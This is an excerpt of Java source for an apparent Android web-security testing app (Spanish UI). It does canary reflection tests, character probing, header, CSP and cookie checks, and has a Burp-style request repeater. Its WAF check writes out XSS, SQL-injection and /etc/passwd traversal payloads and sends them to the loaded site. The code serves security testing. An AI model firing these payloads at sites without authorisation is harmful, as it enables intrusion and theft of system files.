        canaryResults = "Canario enviado por formulario. Esperando a que cargue la página…";
        armPendingTest("canary:form", "canary");
        String js = "(function(){if (!document.forms.length) return 'sin formularios';"
                + "var f = document.forms[0];"
                + "for (var i = 0; i < f.elements.length; i++) { var el = f.elements[i]; if (el.name && (el.tagName === 'INPUT' || el.tagName === 'TEXTAREA')) { el.value = " + org.json.JSONObject.quote(canaryToken.trim()) + "; break; } }"
                + "f.submit(); return 'ok';})()";
        webView.evaluateJavascript(js, value -> {
            if ("sin formularios".equals(unquote(value))) {
                coveragePendingTest = null;
                coveragePendingKind = null;
                canaryResults = "La página no tiene formularios.";
                if (activePanel.equals("OWASP")) renderNow();
            }
        });
        renderNow();
    }

    private void sendCanaryViaUa() {
        if (!checkCanary()) return;
        if (coverageUaBackup == null) coverageUaBackup = webView.getSettings().getUserAgentString();
        webView.getSettings().setUserAgentString(canaryToken.trim());
        armPendingTest("canary:ua", "canary");
        canaryResults = "Canario enviado por User-Agent. Recargando…";
        webView.reload();
        renderNow();
    }

    private void sendCanaryViaReferer() {
        if (!checkCanary()) return;
        String url = webView.getUrl();
        if (url == null) return;
        java.util.HashMap<String, String> headers = new java.util.HashMap<>();
        headers.put("Referer", canaryToken.trim());
        armPendingTest("canary:referer", "canary");
        canaryResults = "Canario enviado por Referer. Cargando…";
        webView.loadUrl(url, headers);
        renderNow();
    }

    private void sendCanaryViaCookie() {
        if (!checkCanary()) return;
        String url = webView.getUrl();
        if (url == null) return;
        android.webkit.CookieManager.getInstance().setCookie(url, "browserdebug_canary=" + Uri.encode(canaryToken.trim()) + "; Path=/");
        android.webkit.CookieManager.getInstance().flush();
        armPendingTest("canary:cookie", "canary");
        canaryResults = "Canario enviado por cookie (browserdebug_canary). Recargando…";
        webView.reload();
        renderNow();
    }

    private void completeCanarySearch(String key) {
        canarySearchTarget = key;
        findCanary();
    }

    private void findCanary() {
        String js = "JSON.stringify((function(){"
                + "var html = document.documentElement.outerHTML;"
                + "var token = " + org.json.JSONObject.quote(canaryToken.trim()) + ";"
                + "var hits = [];"
                + "var idx = 0;"
                + "while ((idx = html.indexOf(token, idx)) >= 0) {"
                + "var before = html.slice(Math.max(0, idx - 150), idx);"
                + "var after = html.slice(idx + token.length, idx + token.length + 80);"
                + "var ctx = 'etiqueta';"
                + "var co = before.lastIndexOf('<!--');"
                + "var cc = before.lastIndexOf('-->');"
                + "if (co > cc) { ctx = 'comentario'; }"
                + "else {"
                + "var lt = before.lastIndexOf('<');"
                + "var gt = before.lastIndexOf('>');"
                + "if (lt > gt) { ctx = 'atributo'; }"
                + "else {"
                + "var tags = before.match(/<([a-zA-Z][a-zA-Z0-9]*)\\b[^>]*>/g);"
                + "var last = tags ? tags[tags.length - 1] : '';"
                + "if (/^<script/i.test(last)) ctx = 'script';"
                + "else if (/^<style/i.test(last)) ctx = 'css';"
                + "var ti = before.lastIndexOf('<title');"
                + "var tc = before.lastIndexOf('</title>');"
                + "if (ti > tc) ctx = 'titulo';"
                + "}"
                + "}"
                + "hits.push({ctx: ctx, snippet: before.slice(-70) + token + after.slice(0, 50)});"
                + "idx += token.length;"
                + "if (hits.length >= 10) break;"
                + "}"
                + "return {count: hits.length, hits: hits};"
                + "})())";
        webView.evaluateJavascript(js, value -> handleCanaryResult(unquote(value)));
    }

    private void handleCanaryResult(String json) {
        String result;
        // v3.3: primer contexto y fragmento del reflejo, para clasificar
        // la severidad por evidencia en addReflectedFinding.
        String firstCtx = "etiqueta";
        String firstSnippet = "";
        try {
            org.json.JSONObject data = new org.json.JSONObject(json);
            int count = data.optInt("count");
            org.json.JSONArray hits = data.optJSONArray("hits");
            if (count == 0) {
                result = "Canario «" + canaryToken.trim() + "» no encontrado en la página: el dato no se refleja en el HTML ni en el DOM.";
            } else {
                java.util.LinkedHashMap<String, Integer> byCtx = new java.util.LinkedHashMap<>();
                StringBuilder out = new StringBuilder();
                out.append("Canario encontrado ").append(count).append(count == 1 ? " vez" : " veces").append(": ");
                if (hits != null) {
                    for (int i = 0; i < hits.length(); i++) {
                        org.json.JSONObject hit = hits.optJSONObject(i);
                        if (hit == null) continue;
                        String ctx = hit.optString("ctx", "etiqueta");
                        // v3.3: se guarda el contexto más peligroso de
                        // todos los reflejos (script > atributo > CSS >
                        // etiqueta > título > comentario), no el primero:
                        // el <title> suele ir antes en el DOM y taparía
                        // un reflejo en el cuerpo.
                        if (firstSnippet.isEmpty() || canaryCtxRank(ctx) > canaryCtxRank(firstCtx)) { firstCtx = ctx; firstSnippet = hit.optString("snippet", ""); }
                        Integer n = byCtx.get(ctx);
                        byCtx.put(ctx, (n == null ? 0 : n) + 1);
                        Integer total = canaryContextCounts.get(ctx);
                        canaryContextCounts.put(ctx, (total == null ? 0 : total) + 1);
                    }
                }
                if (canarySearchTarget != null && !byCtx.isEmpty()) coverageContexts.put(canarySearchTarget, byCtx.keySet().iterator().next());
                boolean first = true;
                for (java.util.Map.Entry<String, Integer> e : byCtx.entrySet()) {
                    if (!first) out.append(", ");
                    out.append(e.getValue()).append(" en ").append(contextName(e.getKey()));
                    first = false;
                }
                out.append(".\n");
                if (hits != null) {
                    for (int i = 0; i < Math.min(hits.length(), 5); i++) {
                        org.json.JSONObject hit = hits.optJSONObject(i);
                        if (hit != null) out.append("• [").append(contextName(hit.optString("ctx", "etiqueta"))).append("] …").append(hit.optString("snippet")).append("…\n");
                    }
                }
                result = out.toString();
            }
        } catch (Exception e) {
            result = "No se pudo buscar el canario: " + json;
        }
        String target = canarySearchTarget;
        canarySearchTarget = null;
        if (target == null) canaryResults = result;
        else coverageResults.put(target, result.split("\n")[0]);
        if (target != null && coveragePendingPageKey != null && pageCoverageKey() != null && !pageCoverageKey().equals(coveragePendingPageKey)) clearCoverageState();
        coveragePendingPageKey = null;
        if (scanRunning && target != null) {
            if (result.startsWith("Canario encontrado")) addReflectedFinding(target, firstCtx, firstSnippet);
            advanceScanForStep(scanCurrentId);
        }
        if (activePanel.equals("OWASP")) renderNow();
    }

    private static final String PROBE_CHARS = "\"'<>()/;:";

    private void showProbeSection() {
        addPanelText("Envía el canario junto con caracteres críticos (" + PROBE_CHARS + ") y comprueba cuáles regresan intactos, cuáles se convierten en entidades HTML (ej. < → &lt;) y cuáles desaparecen. El análisis se hace sobre el HTML serializado del DOM.", Color.LTGRAY);
        addPanelButton("Sondear caracteres por URL (parámetro q)", v -> sendProbeViaUrl());
        addPanelButton("Analizar caracteres ya presentes en la página", v -> analyzeProbeChars(null));
        if (probeResults != null) addPanelText(probeResults, Color.rgb(215, 220, 230));
    }

    private void sendProbeViaUrl() {
        if (!checkCanary()) return;
        armPendingTest("probe:url", "probe");
        String js = "(function(){var u = new URL(location.href); u.searchParams.set('q', " + org.json.JSONObject.quote(canaryToken.trim() + PROBE_CHARS) + "); location.href = u.toString();})()";
        webView.evaluateJavascript(js, null);
        probeResults = "Sonda enviada (canario + " + PROBE_CHARS + "). Esperando a que cargue la página…";
        renderNow();
    }

    private void analyzeProbeChars(String pendingKey) {
        String js = "JSON.stringify((function(){"
                + "var html = document.documentElement.outerHTML;"
                + "var token = " + org.json.JSONObject.quote(canaryToken.trim()) + ";"
                + "var idx = html.indexOf(token);"
                + "if (idx < 0) return {found: false};"
                + "return {found: true, after: html.slice(idx + token.length, idx + token.length + 40)};"
                + "})())";
        webView.evaluateJavascript(js, value -> handleProbeResult(unquote(value), pendingKey));
    }

    private void handleProbeResult(String json, String pendingKey) {
        String result;
        try {
            org.json.JSONObject data = new org.json.JSONObject(json);
            if (!data.optBoolean("found")) {
                result = "La sonda no se encontró en la página: el canario no se refleja, así que no se puede saber cómo se tratan los caracteres.";
            } else {
                String after = data.optString("after", "");
                StringBuilder out = new StringBuilder("Sonda encontrada. Caracteres tras el canario:\n");
                String[] chars = {"\"", "'", "<", ">", "(", ")", "/", ";", ":"};
                String[] entities = {"&quot;", "&#39;", "&lt;", "&gt;", "&#40;", "&#41;", "&#47;", "&#59;", "&#58;"};
                for (int i = 0; i < chars.length; i++) {
                    String c = chars[i];
                    String status;
                    if (after.contains(c)) status = "intacto";
                    else if (after.contains(entities[i]) || after.contains("&#" + (int) c.charAt(0) + ";")) status = "convertido a entidad (" + entities[i] + ")";
                    else status = "eliminado o transformado";
                    out.append("• '").append(c).append("': ").append(status).append("\n");
                }
                out.append("Fragmento tal cual: ").append(after);
                result = out.toString();
            }
        } catch (Exception e) {
            result = "No se pudo analizar la sonda: " + json;
        }
        probeResults = result;
        if (pendingKey != null) coverageResults.put(pendingKey, result.split("\n")[0]);
        coveragePendingPageKey = null;
        if (scanRunning) {
            boolean intact = result.contains(": intacto");
            noteProbeResultOnReflections(intact);
            if (intact && scanFindingCtx.isEmpty()) addScanFindingKeyed("probe-chars", "[MEDIO] Caracteres críticos regresan intactos (ver Caracteres)");
            advanceScanForStep(scanCurrentId);
        }
        if (activePanel.equals("OWASP")) renderNow();
    }

    private void showWafSection() {
        addPanelText("Petición directa (sin cambiar la página): línea base + 3 vectores (XSS <script>, SQLi y path traversal) en el parámetro q. Un WAF se delata por el código de bloqueo (403, 406, 429, 503…) o por su página de bloqueo en el cuerpo.", Color.LTGRAY);
        addPanelButton(wafChecking ? "Probando WAF…" : "Probar WAF (petición directa)", v -> testWaf());
        if (lastHttpErrorSeq > 0) addPanelText("Último error HTTP en el marco principal: " + lastHttpErrorCode + " en " + shortUrl(lastHttpErrorUrl), Color.rgb(215, 220, 230));
        if (lastNetworkError != null) addPanelText("Último error de red en el marco principal: " + lastNetworkError, Color.rgb(215, 220, 230));
        if (wafResults != null) addPanelText(wafResults, Color.rgb(215, 220, 230));
    }

    private void testWaf() {
        String url = webView.getUrl();
        if (url == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (wafChecking) return;
        wafChecking = true;
        // Petición directa (sin navegar el WebView): línea base + 3
        // vectores. Un WAF se delata por el código de bloqueo o por su
        // página de bloqueo en el cuerpo, aunque devuelva 200.
        final String target = url;
        final String ua = webView.getSettings().getUserAgentString();
        wafResults = "Probando WAF (petición directa, 3 vectores)…";
        termPrint("$ waf " + shortUrl(target), NEON_BLUE);
        renderNow();
        new Thread(() -> {
            String[] base = directProbe(target, ua);
            String[][] vectors = {
                {"XSS <script>", "<script>alert(1)</script>"},
                {"SQLi", "' OR '1'='1"},
                {"Traversal", "../../../../etc/passwd"}
            };
            java.util.ArrayList<String> blocked = new java.util.ArrayList<>();
            java.util.ArrayList<String> suspect = new java.util.ArrayList<>();
            for (String[] v : vectors) {
                String reqUrl = Uri.parse(target).buildUpon().appendQueryParameter("q", v[1]).build().toString();
                String[] res = directProbe(reqUrl, ua);
                if (res == null) { termPrint("  " + v[0] + ": sin respuesta", Color.rgb(255, 120, 120)); continue; }
                int code = -1;
                try { code = Integer.parseInt(res[0]); } catch (Exception ignored) { }
                String lower = res[1].toLowerCase(java.util.Locale.ROOT);
                boolean blockCode = code == 403 || code == 406 || code == 409 || code == 418 || code == 419 || code == 429 || code == 501 || code == 503;
                boolean fingerprint = lower.contains("cloudflare") || lower.contains("mod_security") || lower.contains("modsecurity") || lower.contains("akamai") || lower.contains("incapsula") || lower.contains("sucuri") || lower.contains("attention required") || lower.contains("access denied") || lower.contains("request blocked") || lower.contains("blocked by") || lower.contains("security check") || lower.contains("ray id") || lower.contains("not acceptable");
                if (blockCode) { blocked.add(v[0] + " (HTTP " + code + ")"); termPrint("  " + v[0] + ": BLOQUEADO (HTTP " + code + ")", Color.rgb(255, 120, 120)); }
                else if (fingerprint) { suspect.add(v[0]); termPrint("  " + v[0] + ": página de bloqueo sospechosa (HTTP " + code + ")", Color.rgb(255, 205, 100)); }
                else termPrint("  " + v[0] + ": sin bloqueo (HTTP " + code + ")", Color.rgb(215, 220, 230));
                try { Thread.sleep(300); } catch (InterruptedException ignored) { }
            }
            final String result;
            if (!blocked.isEmpty()) result = "WAF o bloqueo activo: " + String.join(", ", blocked) + ".";
            else if (!suspect.isEmpty()) result = "Posible WAF: " + String.join(", ", suspect) + " devolvieron una página de bloqueo sin código de bloqueo.";
            else if (base != null && ("403".equals(base[0]) || "406".equals(base[0]) || "429".equals(base[0]) || "503".equals(base[0]))) result = "La página base ya devuelve HTTP " + base[0] + " sin payload: el sitio bloquea o limita estas peticiones.";
            else result = "Sin bloqueo detectado en 3 vectores (XSS, SQLi, traversal). Eso no prueba que no haya WAF: puede filtrar sin bloquear.";
            runOnUiThread(() -> {
                wafChecking = false;
                wafResults = result;
                coverageResults.put("waf:script", result);
                coveragePendingPageKey = null;
                // v3.3 (E): el WAF no es un hallazgo, es cobertura. Se
                // guarda en scanWafNote y se muestra en la sección
                // "Cobertura" del reporte, no en la lista de hallazgos.
                scanWafNote = result;
                if (scanRunning) advanceScanIfCurrent("waf");
                termPrint("→ " + result, Color.rgb(215, 220, 230));
                if (activePanel.equals("OWASP")) renderNow();
            });
        }).start();
    }

    private void showCspSection() {
        addPanelText("Analiza las cabeceras de respuesta de la URL actual (petición propia de la app) y revisa la política Content-Security-Policy y sus configuraciones débiles.", Color.LTGRAY);
        addPanelButton(cspAnalyzing ? "Analizando cabeceras…" : "Analizar cabeceras (CSP)", v -> analyzeHeaders());
        if (cspResults != null) addPanelText(cspResults, Color.rgb(215, 220, 230));
    }

    private void showCookieSection() {
        addPanelText("Revisa las cookies que envía el servidor (Set-Cookie) y si tienen HttpOnly. Sin HttpOnly, un XSS exitoso puede robar la sesión con document.cookie. Las cookies que solo existen en document.cookie fueron creadas por JavaScript y nunca tienen HttpOnly.", Color.LTGRAY);
        addPanelButton(cspAnalyzing ? "Analizando cabeceras…" : "Revisar cookies del servidor", v -> analyzeHeaders());
        if (cookieResults != null) addPanelText(cookieResults, Color.rgb(215, 220, 230));
    }

    private void analyzeHeaders() {
        String url = webView.getUrl();
        if (url == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (cspAnalyzing) return;
        cspAnalyzing = true;
        cspResults = "Pidiendo cabeceras de " + shortUrl(url) + "…";
        cookieResults = null;
        // El User-Agent y las cookies de sesión se capturan aquí, en el
        // hilo principal: llamar a métodos de WebView desde el hilo de
        // fondo rompe con "A WebView method was called on thread".
        final String ua = webView.getSettings().getUserAgentString();
        final String sessionCookies = android.webkit.CookieManager.getInstance().getCookie(url);
        termPrint("$ cabeceras " + shortUrl(url), NEON_BLUE);
        renderNow();
        final String target = url;
        new Thread(() -> {
            String csp = null;
            String cspReportOnly = null;
            String hsts = null, xfo = null, xcto = null, referrer = null, permissions = null, server = null, poweredBy = null;
            java.util.ArrayList<String> setCookies = new java.util.ArrayList<>();
            String error = null;
            int code = -1;
            // Cadena de redirecciones manual (máx. 5 saltos): se recogen
            // las Set-Cookie de cada salto y las cabeceras de seguridad de
            // la respuesta final (con fallback a saltos anteriores).
            String current = target;
            for (int hop = 0; hop <= 5; hop++) {
                java.net.HttpURLConnection conn = null;
                try {
                    conn = (java.net.HttpURLConnection) new java.net.URL(current).openConnection();
                    conn.setConnectTimeout(5000);
                    conn.setReadTimeout(6000);
                    conn.setRequestProperty("User-Agent", ua);
                    if (sessionCookies != null && !sessionCookies.isEmpty()) conn.setRequestProperty("Cookie", sessionCookies);
                    conn.setInstanceFollowRedirects(false);
                    code = conn.getResponseCode();
                    java.util.Map<String, java.util.List<String>> headers = conn.getHeaderFields();
                    if (headers != null) {
                        for (java.util.Map.Entry<String, java.util.List<String>> e : headers.entrySet()) {
                            if (e.getKey() == null || e.getValue().isEmpty()) continue;
                            String k = e.getKey().toLowerCase(java.util.Locale.ROOT);
                            if (k.equals("content-security-policy") && csp == null) csp = e.getValue().get(0);
                            else if (k.equals("content-security-policy-report-only") && cspReportOnly == null) cspReportOnly = e.getValue().get(0);
                            else if (k.equals("set-cookie")) setCookies.addAll(e.getValue());
                            else if (k.equals("strict-transport-security") && hsts == null) hsts = e.getValue().get(0);
                            else if (k.equals("x-frame-options") && xfo == null) xfo = e.getValue().get(0);
                            else if (k.equals("x-content-type-options") && xcto == null) xcto = e.getValue().get(0);
                            else if (k.equals("referrer-policy") && referrer == null) referrer = e.getValue().get(0);
                            else if (k.equals("permissions-policy") && permissions == null) permissions = e.getValue().get(0);
                            else if (k.equals("server") && server == null) server = e.getValue().get(0);
                            else if (k.equals("x-powered-by") && poweredBy == null) poweredBy = e.getValue().get(0);
                        }
                    }
                    String loc = conn.getHeaderField("Location");
                    if ((code == 301 || code == 302 || code == 303 || code == 307 || code == 308) && loc != null && hop < 5) {
                        try { current = new java.net.URL(new java.net.URL(current), loc).toString(); } catch (Exception e) { break; }
                        conn.disconnect();
                        continue;
                    }
                    try { java.io.InputStream in = conn.getInputStream(); if (in != null) { byte[] b = new byte[4096]; int read, total = 0; while ((read = in.read(b)) != -1 && total < 64 * 1024) total += read; in.close(); } } catch (Exception ignored) { }
                    break;
                } catch (Exception e) {
                    error = e.getMessage();
                    break;
                } finally {
                    if (conn != null) conn.disconnect();
                }
            }
            final String cspFinal = csp;
            final String cspRoFinal = cspReportOnly;
            final java.util.ArrayList<String> cookiesFinal = setCookies;
            final String errorFinal = error;
            final int codeFinal = code;
            final String securityFinal = buildSecurityHeadersResult(hsts, xfo, xcto, referrer, permissions, server, poweredBy, error);
            runOnUiThread(() -> {
                cspAnalyzing = false;
                cspResults = buildCspResult(cspFinal, cspRoFinal, errorFinal);
                cookieResults = buildCookieResult(cookiesFinal, errorFinal);
                securityHeadersResults = securityFinal;
                if (errorFinal == null) termPrint("→ HTTP " + codeFinal + " · CSP " + (cspFinal == null ? "ausente" : "presente") + " · cookies: " + cookiesFinal.size(), Color.rgb(215, 220, 230));
                else termPrint("→ error: " + errorFinal, Color.rgb(255, 120, 120));
                // v3.3 (E): el valor real de la CSP se guarda para la
                // sección propia del reporte; el hallazgo lleva el valor
                // resumido, no solo "débil o ausente".
                scanCspValue = cspFinal;
                if (scanRunning) {
                    if (cspFinal == null) addScanFindingKeyed("csp", "[INFO] Sin CSP (ver sección CSP)");
                    else if (cspFinal.toLowerCase(java.util.Locale.ROOT).contains("unsafe-inline") || cspFinal.toLowerCase(java.util.Locale.ROOT).contains("unsafe-eval")) addScanFindingKeyed("csp", "[MEDIO] CSP débil: " + shortCsp(cspFinal) + " (ver sección CSP)");
                    else addScanFindingKeyed("csp", "[INFO] CSP presente sin unsafe-inline ni unsafe-eval (ver sección CSP)");
                    if (cookieResults != null && cookieResults.contains("HttpOnly: NO")) addScanFindingKeyed("cookie-httponly", "[MEDIO] Hay cookies sin HttpOnly (ver sección Cookies)");
                    if (cookieResults != null && cookieResults.contains("Secure: NO")) addScanFindingKeyed("cookie-secure", "[MEDIO] Hay cookies sin Secure (ver sección Cookies)");
                    if (cookieResults != null && cookieResults.contains("SameSite: sin SameSite")) addScanFindingKeyed("cookie-samesite", "[BAJO] Hay cookies sin SameSite (ver sección Cookies)");
                    if (securityFinal != null && securityFinal.contains("Strict-Transport-Security: ausente")) addScanFindingKeyed("hsts", "[MEDIO] Falta Strict-Transport-Security");
                    if (securityFinal != null && securityFinal.contains("X-Frame-Options: ausente")) addScanFindingKeyed("xfo", "[MEDIO] Falta X-Frame-Options (clickjacking)");
                    if (securityFinal != null && securityFinal.contains("X-Content-Type-Options: ausente")) addScanFindingKeyed("xcto", "[MEDIO] Falta X-Content-Type-Options");
                    advanceScanIfCurrent("headers");
                }
                if (activePanel.equals("OWASP")) renderNow();
            });
        }).start();
    }

    private String buildSecurityHeadersResult(String hsts, String xfo, String xcto, String referrer, String permissions, String server, String poweredBy, String error) {
        if (error != null) return "No se pudieron leer las cabeceras: " + error;
        StringBuilder out = new StringBuilder("Cabeceras de seguridad:\n");
        out.append("• Strict-Transport-Security: ").append(hsts == null ? "ausente" : hsts).append("\n");
        out.append("• X-Frame-Options: ").append(xfo == null ? "ausente" : xfo).append("\n");
        out.append("• X-Content-Type-Options: ").append(xcto == null ? "ausente" : xcto).append("\n");
        out.append("• Referrer-Policy: ").append(referrer == null ? "ausente" : referrer).append("\n");
        out.append("• Permissions-Policy: ").append(permissions == null ? "ausente" : permissions).append("\n");
        out.append("• Server: ").append(server == null ? "no declarado" : server).append("\n");
        out.append("• X-Powered-By: ").append(poweredBy == null ? "no declarado" : poweredBy);
        return out.toString();
    }

    private String buildCspResult(String csp, String cspReportOnly, String error) {
        if (error != null) return "No se pudieron leer las cabeceras: " + error;
        StringBuilder out = new StringBuilder();
        if (csp == null) {
            out.append("Sin CSP: la página no envía Content-Security-Policy. Cualquier script en línea o eval() no está restringido por CSP.");
        } else {
            out.append("CSP presente:\n").append(csp).append("\n");
            java.util.ArrayList<String> weak = new java.util.ArrayList<>();
            String lower = csp.toLowerCase(java.util.Locale.ROOT);
            if (lower.contains("unsafe-inline")) weak.add("unsafe-inline (permite scripts y estilos en línea)");
            if (lower.contains("unsafe-eval")) weak.add("unsafe-eval (permite eval() y Function())");
            if (lower.contains("data:") && (lower.contains("script-src") || lower.contains("default-src"))) weak.add("data: en script-src/default-src (permite scripts en data:)");
            if (lower.contains("script-src *") || lower.contains("script-src 'self' *") || lower.contains("default-src *")) weak.add("comodín * en script-src/default-src");
            if (!lower.contains("script-src") && !lower.contains("default-src")) weak.add("sin script-src ni default-src (no restringe scripts)");
            if (weak.isEmpty()) out.append("Sin configuraciones débiles evidentes (sin unsafe-inline, unsafe-eval ni comodines).");
            else { out.append("Configuraciones débiles:\n"); for (String w : weak) out.append("• ").append(w).append("\n"); }
        }
        if (cspReportOnly != null) out.append("\nHay además una CSP en modo report-only (no se aplica, solo reporta): ").append(cspReportOnly);
        return out.toString();
    }

    private String buildCookieResult(java.util.ArrayList<String> setCookies, String error) {
        if (error != null) return "No se pudieron leer las cabeceras: " + error;
        if (setCookies.isEmpty()) return "El servidor no envió cookies Set-Cookie en esta respuesta. Las cookies visibles en document.cookie (si las hay) fueron creadas por JavaScript y no pueden tener HttpOnly.";
        StringBuilder out = new StringBuilder();
        int withHttpOnly = 0;
        for (String sc : setCookies) {
            String[] parts = sc.split(";");
            String name = parts.length > 0 ? parts[0].trim() : sc;
            String lower = sc.toLowerCase(java.util.Locale.ROOT);
            boolean httpOnly = lower.contains("httponly");
            boolean secure = lower.contains("secure");
            String sameSite = lower.contains("samesite=strict") ? "Strict" : lower.contains("samesite=lax") ? "Lax" : lower.contains("samesite=none") ? "None" : "sin SameSite";
            if (httpOnly) withHttpOnly++;
            out.append("• ").append(name)
                    .append("  ·  HttpOnly: ").append(httpOnly ? "SÍ" : "NO")
                    .append("  ·  Secure: ").append(secure ? "SÍ" : "NO")
                    .append("  ·  SameSite: ").append(sameSite).append("\n");
        }
        out.append(withHttpOnly).append("/").append(setCookies.size()).append(" cookies con HttpOnly. ");
        if (withHttpOnly < setCookies.size()) out.append("Las que no lo tienen pueden ser robadas con document.cookie si hay un XSS exitoso.");
        else out.append("Todas tienen HttpOnly: document.cookie no las expone.");
        return out.toString();
    }

    private void analyzePageSinks() {
        String js = "JSON.stringify((function(){"
                + "var text = '';"
                + "for (var i = 0; i < document.scripts.length; i++) text += document.scripts[i].textContent + '\\n';"
                + "var sinks = ['innerHTML','outerHTML','document.write','document.writeln','eval(','Function(','insertAdjacentHTML','.html(','dangerouslySetInnerHTML','v-html'];"
                + "var out = {};"
                + "sinks.forEach(function(s){ var n = 0, idx = 0; while ((idx = text.indexOf(s, idx)) >= 0) { n++; idx += s.length; } if (n > 0) out[s] = n; });"
                + "return out;"
                + "})())";
        webView.evaluateJavascript(js, value -> {
            try {
                org.json.JSONObject data = new org.json.JSONObject(unquote(value));
                if (data.length() == 0) pageSinkResults = "Sumideros en los scripts de la página: ninguno detectado.";
                else {
                    StringBuilder out = new StringBuilder("Sumideros en los scripts de la página: ");
                    java.util.Iterator<String> keys = data.keys();
                    boolean first = true;
                    while (keys.hasNext()) { String k = keys.next(); if (!first) out.append(", "); out.append(k).append(" ×").append(data.optInt(k)); first = false; }
                    pageSinkResults = out.toString();
                }
            } catch (Exception e) {
                pageSinkResults = "No se pudieron analizar los scripts de la página.";
            }
            if (activePanel.equals("OWASP")) renderNow();
        });
    }

    // Repetidor y Decodificador estilo Burp (v1.9). El Repetidor reenvía
    // una petición editada (método, URL, cabeceras y cuerpo) directo desde
    // el teléfono, con las cookies de la sesión del WebView y su
    // User-Agent salvo que se cambien en las cabeceras. El Decodificador
    // convierte entre Base64, URL, entidades HTML y hexadecimal, y su
    // resultado se puede copiar al cuerpo del Repetidor.
    private EditText panelEditText(String text, String hint, int heightDp) {
        EditText input = new EditText(this);
        input.setSingleLine(false);
        input.setTextColor(Color.WHITE);
        input.setHintTextColor(Color.LTGRAY);
        input.setHint(hint);
        input.setTextSize(12);
        input.setPadding(dp(8), dp(6), dp(8), dp(6));
        input.setBackgroundColor(Color.rgb(43, 48, 58));
        input.setText(text == null ? "" : text);
        panelContent.addView(input, new LinearLayout.LayoutParams(-1, dp(heightDp)));
        return input;
    }

    private void showRepeaterPanel() {
        addPanelText("Repetidor · estilo Burp", NEON_BLUE_HEADING);
        addPanelText("Edita una petición y reenvíala. Sale directa desde el teléfono, con las cookies de la sesión del WebView y su User-Agent, salvo que los cambies en las cabeceras.", Color.LTGRAY);
        addPanelButton(repeaterView.equals("rep") ? "● Repetidor" : "Repetidor", v -> { repeaterView = "rep"; renderNow(); });
        addPanelButton(repeaterView.equals("int") ? "● Intruso" : "Intruso", v -> { repeaterView = "int"; renderNow(); });
        if (repeaterView.equals("int")) { showIntruderPanel(); return; }
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        EditText methodInput = new EditText(this);
        methodInput.setSingleLine(true);
        methodInput.setTextColor(Color.WHITE);
        methodInput.setHintTextColor(Color.LTGRAY);
        methodInput.setHint("GET");
        methodInput.setTextSize(12);
        methodInput.setPadding(dp(8), dp(6), dp(8), dp(6));
        methodInput.setBackgroundColor(Color.rgb(43, 48, 58));
        methodInput.setText(repeaterMethod);
        methodInput.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
            public void onTextChanged(CharSequence s, int st, int before, int count) { repeaterMethod = s.toString(); }
            public void afterTextChanged(android.text.Editable e) { }
        });
        EditText urlInput = new EditText(this);
        urlInput.setSingleLine(true);
        urlInput.setTextColor(Color.WHITE);
        urlInput.setHintTextColor(Color.LTGRAY);
        urlInput.setHint("https://…");
        urlInput.setTextSize(12);
        urlInput.setPadding(dp(8), dp(6), dp(8), dp(6));
        urlInput.setBackgroundColor(Color.rgb(43, 48, 58));
        urlInput.setText(repeaterUrl);
        urlInput.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
            public void onTextChanged(CharSequence s, int st, int before, int count) { repeaterUrl = s.toString(); }
            public void afterTextChanged(android.text.Editable e) { }
        });
        row.addView(methodInput, new LinearLayout.LayoutParams(dp(78), dp(40)));
        row.addView(urlInput, new LinearLayout.LayoutParams(0, dp(40), 1));
        panelContent.addView(row, new LinearLayout.LayoutParams(-1, -2));
        addPanelText("Parámetros (se añaden a la URL al enviar; se llenan solos al tocar una petición del registro)", Color.WHITE);
        for (int i = 0; i < repeaterParams.size(); i++) {
            final int idx = i;
            String[] p = repeaterParams.get(i);
            LinearLayout prow = new LinearLayout(this);
            prow.setOrientation(LinearLayout.HORIZONTAL);
            EditText nameInput = paramEditText(p[0], "nombre");
            nameInput.addTextChangedListener(new android.text.TextWatcher() {
                public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
                public void onTextChanged(CharSequence s, int st, int before, int count) { repeaterParams.get(idx)[0] = s.toString(); }
                public void afterTextChanged(android.text.Editable e) { }
            });
            EditText valueInput = paramEditText(p[1], "valor");
            valueInput.addTextChangedListener(new android.text.TextWatcher() {
                public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
                public void onTextChanged(CharSequence s, int st, int before, int count) { repeaterParams.get(idx)[1] = s.toString(); }
                public void afterTextChanged(android.text.Editable e) { }
            });
            Button del = new Button(this);
            del.setText("✕");
            del.setTextColor(Color.WHITE);
            del.setTextSize(12);
            del.setPadding(dp(4), dp(4), dp(4), dp(4));
            del.setBackgroundColor(Color.rgb(43, 48, 58));
            del.setOnClickListener(v -> { repeaterParams.remove(idx); renderNow(); });
            prow.addView(nameInput, new LinearLayout.LayoutParams(0, dp(40), 1));
            prow.addView(valueInput, new LinearLayout.LayoutParams(0, dp(40), 1));
            prow.addView(del, new LinearLayout.LayoutParams(dp(40), dp(40)));
            panelContent.addView(prow, new LinearLayout.LayoutParams(-1, -2));
        }
        addPanelButton("Añadir parámetro", v -> { repeaterParams.add(new String[]{"", ""}); renderNow(); });
        addPanelButton("Cargar parámetros de la URL", v -> loadParamsFromUrl());
        addPanelButton("Ejecutar GET con estos parámetros", v -> { repeaterMethod = "GET"; sendRepeaterRequest(); });
        addPanelText("Cabeceras (una por línea, Nombre: valor)", Color.WHITE);
        EditText headersInput = panelEditText(repeaterHeaders, "Content-Type: application/json", 72);
        headersInput.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
            public void onTextChanged(CharSequence s, int st, int before, int count) { repeaterHeaders = s.toString(); }
            public void afterTextChanged(android.text.Editable e) { }
        });
        addPanelText("Cuerpo", Color.WHITE);
        EditText bodyInput = panelEditText(repeaterBody, "Cuerpo de la petición (POST, PUT, PATCH…)", 72);
        bodyInput.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
            public void onTextChanged(CharSequence s, int st, int before, int count) { repeaterBody = s.toString(); }
            public void afterTextChanged(android.text.Editable e) { }
        });
        addPanelButton(repeaterSending ? "Enviando…" : "Enviar petición", v -> sendRepeaterRequest());
